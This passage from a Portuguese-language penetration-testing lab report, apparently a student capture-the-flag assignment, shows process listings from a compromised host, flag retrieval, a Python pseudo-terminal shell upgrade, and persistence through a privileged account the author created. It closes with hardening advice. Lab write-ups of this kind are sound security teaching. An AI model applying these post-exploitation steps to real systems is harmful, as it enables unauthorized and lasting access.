lightdm   1219  0.0  0.3 457888 13228 ?        Ssl  18:28   0:00 /usr/lib/x86_64-linux-gnu/indicator-datetime/in
lightdm   1220  0.0  0.7 563752 31492 ?        Ssl  18:28   0:00 /usr/lib/x86_64-linux-gnu/indicator-keyboard/in
lightdm   1221  0.0  0.2 737028 11804 ?        Ssl  18:28   0:00 /usr/lib/x86_64-linux-gnu/indicator-sound/indic
lightdm   1222  0.0  0.1 821652  6424 ?        Ssl  18:28   0:00 /usr/lib/x86_64-linux-gnu/indicator-session/ind
lightdm   1235  0.0  0.3 403144 13076 ?        Ssl  18:28   0:00 /usr/lib/x86_64-linux-gnu/indicator-application
lightdm   1261  0.0  0.2 416288 10440 ?        Sl   18:28   0:00 /usr/bin/pulseaudio --start --log-target=syslog
rtkit     1273  0.0  0.0 183540  2912 ?        SNsl 18:28   0:00 /usr/lib/rtkit/rtkit-daemon
root      1304  0.0  0.2 347136  9944 ?        Ssl  18:28   0:00 /usr/lib/upower/upowerd
daemon    1307  1.9  0.5 373708 23284 ?        S    19:04   1:02 /opt/lampp/bin/httpd -k start -E /opt/lampp/log
colord    1330  0.0  0.2 301260 10816 ?        Ssl  18:28   0:00 /usr/lib/colord/colord
root      1356  0.0  2.3 582768 96208 ?        Ssl  18:29   0:01 /usr/bin/dockerd -H fd:// --containerd=/run/con
root      1390  0.0  0.0  15932  1940 tty1     Ss+  18:29   0:00 /sbin/agetty --noclear tty1 linux
root      1403  0.0  0.0      0     0 ?        S    19:17   0:00 [kworker/0:0]
daemon    1416  2.5  0.5 369452 23652 ?        S    19:17   1:01 /opt/lampp/bin/httpd -k start -E /opt/lampp/log
daemon    1504  0.7  0.4 373692 18400 ?        S    19:27   0:14 /opt/lampp/bin/httpd -k start -E /opt/lampp/log
root      1505  0.0  0.0      0     0 ?        S    19:29   0:00 [kworker/u4:0]
root      1530  0.0  0.0      0     0 ?        S    19:30   0:01 [kworker/1:0]
daemon    1578  0.0  0.2 340204 11588 ?        S    19:31   0:00 /opt/lampp/bin/httpd -k start -E /opt/lampp/log
daemon    1586  0.0  0.2 340204 11608 ?        S    19:31   0:00 /opt/lampp/bin/httpd -k start -E /opt/lampp/log
daemon    1601  0.0  0.2 340204 11608 ?        S    19:31   0:00 /opt/lampp/bin/httpd -k start -E /opt/lampp/log
daemon    1605  0.0  0.3 340204 15288 ?        S    19:31   0:00 /opt/lampp/bin/httpd -k start -E /opt/lampp/log
daemon    1614  0.0  0.2 340204 11588 ?        S    19:31   0:00 /opt/lampp/bin/httpd -k start -E /opt/lampp/log
daemon    1620  0.0  0.2 340204 11588 ?        S    19:31   0:00 /opt/lampp/bin/httpd -k start -E /opt/lampp/log
daemon    1627  0.0  0.2 340204 11608 ?        S    19:31   0:00 /opt/lampp/bin/httpd -k start -E /opt/lampp/log
root      1701  0.0  0.0      0     0 ?        S    19:40   0:00 [kworker/0:2]
root      1702  0.0  0.0      0     0 ?        S    19:41   0:00 [kworker/u4:1]
root      1775  0.0  0.0      0     0 ?        S    19:48   0:00 [kworker/1:1]
root      1849  0.0  0.0      0     0 ?        S    19:57   0:00 [kworker/0:1]
admin     1851  0.0  0.0  37360  3300 pts/9    R+   19:57   0:00 ps aux
root      2442  0.0  0.1  93276  7588 ?        Ss   18:34   0:00 /usr/sbin/cupsd -l
root      2443  0.0  0.2 274808  8940 ?        Ssl  18:34   0:00 /usr/sbin/cups-browsed
root      4410  0.0  0.2 275888  8436 ?        Ssl  18:35   0:00 /usr/lib/accountsservice/accounts-daemon
root      9673  0.0  0.1  94924  6836 ?        Ss   18:40   0:00 sshd: admin [priv]
admin     9678  0.0  0.1  45140  4500 ?        Ss   18:40   0:00 /lib/systemd/systemd --user
admin     9679  0.0  0.0 145240  1976 ?        S    18:40   0:00 (sd-pam)
admin     9730  0.0  0.0  94924  3476 ?        R    18:41   0:00 sshd: admin@pts/9
admin     9731  0.0  0.1  22620  5228 pts/9    Ss   18:41   0:00 -bash
root     10486  0.0  0.1 151520  7668 ?        Sl   18:47   0:00 /usr/bin/docker-proxy -proto tcp -host-ip 0.0.0
root     10492  0.0  0.1 151520  7568 ?        Sl   18:47   0:00 /usr/bin/docker-proxy -proto tcp -host-ip :: -h
root     10504  0.0  0.1 151520  7640 ?        Sl   18:47   0:00 /usr/bin/docker-proxy -proto tcp -host-ip 0.0.0
root     10510  0.0  0.1 225252  7600 ?        Sl   18:47   0:00 /usr/bin/docker-proxy -proto tcp -host-ip :: -h
root     10525  0.0  0.2 113372 10200 ?        Sl   18:47   0:00 /usr/bin/containerd-shim-runc-v2 -namespace mob
root     10556  0.0  0.4  48024 18212 ?        Ss   18:47   0:00 /usr/bin/python /usr/bin/supervisord
root     10643  0.0  0.5 339932 23224 ?        Ss   18:47   0:00 /opt/lampp/bin/httpd -k start -E /opt/lampp/log
root     10664  0.0  0.0   4504  1760 ?        S    18:47   0:00 /bin/sh /opt/lampp/bin/mysqld_safe --datadir=/o
999      10814  0.0  1.9 1067532 80696 ?       Sl   18:47   0:01 /opt/lampp/sbin/mysqld --basedir=/opt/lampp --d
daemon   10843  0.0  0.1 335716  7224 ?        S    18:47   0:00 /opt/lampp/bin/httpd -k start -E /opt/lampp/log
daemon   10856  0.0  0.0  49628  3108 ?        Ss   18:47   0:00 proftpd: (accepting connections)
root     11930  0.0  0.2 279116  8308 ?        Ssl  18:48   0:00 /usr/lib/policykit-1/polkitd --no-debug
whoopsie 12010  0.0  0.3 382156 12436 ?        Ssl  18:48   0:00 /usr/bin/whoopsie -f
avahi    12450  0.0  0.0  44904  3664 ?        Ss   18:49   0:00 avahi-daemon: running [tp4.local]
avahi    12451  0.0  0.0  44780   336 ?        S    18:49   0:00 avahi-daemon: chroot helper
root     26575  0.0  0.0      0     0 ?        S<   18:49   0:00 [bioset]
root     26576  0.0  0.0      0     0 ?        S<   18:49   0:00 [xfsalloc]
root     26577  0.0  0.0      0     0 ?        S<   18:49   0:00 [xfs_mru_cache]
root     26590  0.0  0.0      0     0 ?        S    18:49   0:00 [jfsIO]
root     26591  0.0  0.0      0     0 ?        S    18:49   0:00 [jfsCommit]
root     26592  0.0  0.0      0     0 ?        S    18:49   0:00 [jfsCommit]
root     26593  0.0  0.0      0     0 ?        S    18:49   0:00 [jfsSync]
root     26635  0.0  0.0      0     0 ?        S<   18:49   0:00 [bioset]
```
**Comando Para encontrar a flag:**

```bash
find / -name flag_interactive_shell.txt
```
**Resultado:**

```bash
cat /var/lib/docker/overlay2/80f04660c18c2bc9f0f4a3ebc00696dabef279670dc6831c5e03f75ff59582be/diff/tmp/flag_interactive_shell.txt
Desafio 3 do TP4 executado com sucesso!
```
Os resultados confirmaram que a sessão estabelecida possuía capacidade de interação adequada com o sistema operacional, permitindo a continuidade das atividades previstas para o laboratório.

## Aprimoramento da Interatividade da Sessão

Após o estabelecimento da conexão remota, foi realizado o aprimoramento da sessão por meio da criação de um pseudo-terminal (PTY). Essa etapa permitiu obter funcionalidades equivalentes às de um terminal Linux convencional, incluindo melhor tratamento de entrada e saída padrão, suporte a aplicações interativas e gerenciamento adequado de processos.

A melhoria da sessão possibilitou a execução confiável dos comandos de enumeração e validação previstos no escopo do laboratório, aumentando a estabilidade operacional durante a fase de análise do sistema comprometido.

**Comando utilizado para elevar o shell:**

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
## Persistência e Avaliação de Robustez da Autenticação

### Objetivo da Etapa

Esta etapa teve como objetivo analisar mecanismos de manutenção de acesso em um ambiente controlado de laboratório e avaliar a robustez dos controles de autenticação implementados no sistema alvo.

O foco consistiu em compreender os impactos que mecanismos de acesso persistente podem causar em um ambiente comprometido e verificar a capacidade do sistema em resistir a tentativas de autenticação indevidas.

### Análise de Persistência

Após a obtenção de acesso autorizado ao ambiente, foi realizada uma avaliação conceitual de mecanismos que poderiam ser utilizados para manutenção de acesso ao sistema.

Entre os mecanismos normalmente encontrados em incidentes reais destacam-se:

- Contas de usuário adicionais;

- Chaves SSH não autorizadas;

- Tarefas agendadas;

- Serviços configurados para inicialização automática;

- Alterações em arquivos de inicialização do sistema.

A análise demonstrou que a criação de acessos persistentes representa um risco significativo para a segurança da informação, pois permite que um invasor retorne ao ambiente mesmo após o encerramento da sessão original, dessa forma, criou-se um usuario privilegiado no alvo para posterior acesso mantendo a persistencia.

### Impacto da Persistência

A presença de mecanismos persistentes pode ocasionar diversos impactos operacionais.

- Acesso contínuo ao ambiente comprometido;

- Dificuldade de detecção por equipes de defesa;

- Possibilidade de movimentação lateral;

- Coleta contínua de informações;

- Ampliação da superfície de ataque.

### Avaliação da Robustez da Autenticação

Também foi realizada uma análise da exposição do serviço SSH identificado durante a fase de reconhecimento.

Os resultados do Nessus indicaram que o serviço aceitava autenticação baseada em senha, aumentando a superfície de ataque caso políticas de senhas fracas fossem utilizadas.

```bash
SSH Server Supports Password Authentication
```
Essa configuração torna essencial a adoção de medidas como:

- Senhas fortes;

- Autenticação multifator;

- Bloqueio por tentativas excessivas;

- Restrição de acesso por endereço IP;

- Utilização preferencial de chaves criptográficas.

### Validação da Flag

Após a conclusão das atividades previstas para a etapa, foi possível acessar o arquivo de validação disponibilizado pelo ambiente.

```bash
flag_persistence_master.txt
```
Conteúdo encontrado:

```bash
Desafio 5 do TP4 executado com sucesso!
```
## Conclusão

O desenvolvimento deste projeto permitiu aplicar, de forma prática e estruturada, os principais conceitos relacionados à Segurança Ofensiva e às metodologias utilizadas em testes de intrusão. A execução das etapas previstas possibilitou compreender como um atacante pode evoluir desde a fase inicial de reconhecimento até a obtenção de acesso e análise do ambiente comprometido.

Durante a fase de reconhecimento foram identificados diversos serviços expostos na máquina alvo, incluindo SSH, HTTP e HTTPS. A combinação de ferramentas como Nmap, Nessus, Nikto e Gobuster permitiu mapear a superfície de ataque de forma abrangente, revelando vulnerabilidades relacionadas à utilização de softwares obsoletos, protocolos criptográficos inseguros e configurações inadequadas do servidor web.

A etapa de análise e validação demonstrou a importância da correlação entre diferentes fontes de informação. Os resultados obtidos evidenciaram que a utilização de componentes fora de suporte, como Ubuntu 16.04, PHP 5.6.30 e OpenSSL 1.0.2j, representa um fator crítico de risco, uma vez que amplia significativamente a possibilidade de exploração por meio de vulnerabilidades conhecidas. A utilização do Metasploit Framework permitiu validar tecnicamente diversos achados e identificar vetores de ataque potencialmente exploráveis.

As fases subsequentes permitiram verificar a viabilidade de acesso ao ambiente e analisar os impactos decorrentes da obtenção de uma sessão interativa. A execução de comandos de inspeção possibilitou coletar informações relevantes sobre o sistema comprometido e compreender a importância da qualidade da interação obtida após o acesso inicial.

Também foi possível observar como mecanismos de persistência podem representar riscos significativos para a segurança de um ambiente. A análise realizada demonstrou que controles inadequados de autenticação, gestão de usuários e monitoramento podem favorecer a manutenção indevida de acesso por longos períodos, dificultando processos de detecção e resposta a incidentes.

De forma geral, os resultados obtidos evidenciam a relevância da adoção de boas práticas de segurança, incluindo atualização contínua de sistemas, desativação de serviços desnecessários, fortalecimento dos mecanismos de autenticação e monitoramento constante da infraestrutura. A realização periódica de avaliações de segurança também se mostra essencial para identificar vulnerabilidades antes que possam ser exploradas por agentes maliciosos.

Por fim, o projeto atingiu os objetivos propostos, proporcionando experiência prática na utilização de ferramentas e metodologias empregadas em Segurança Ofensiva, ao mesmo tempo em que reforçou a importância da gestão adequada de vulnerabilidades para a proteção de sistemas e informações.
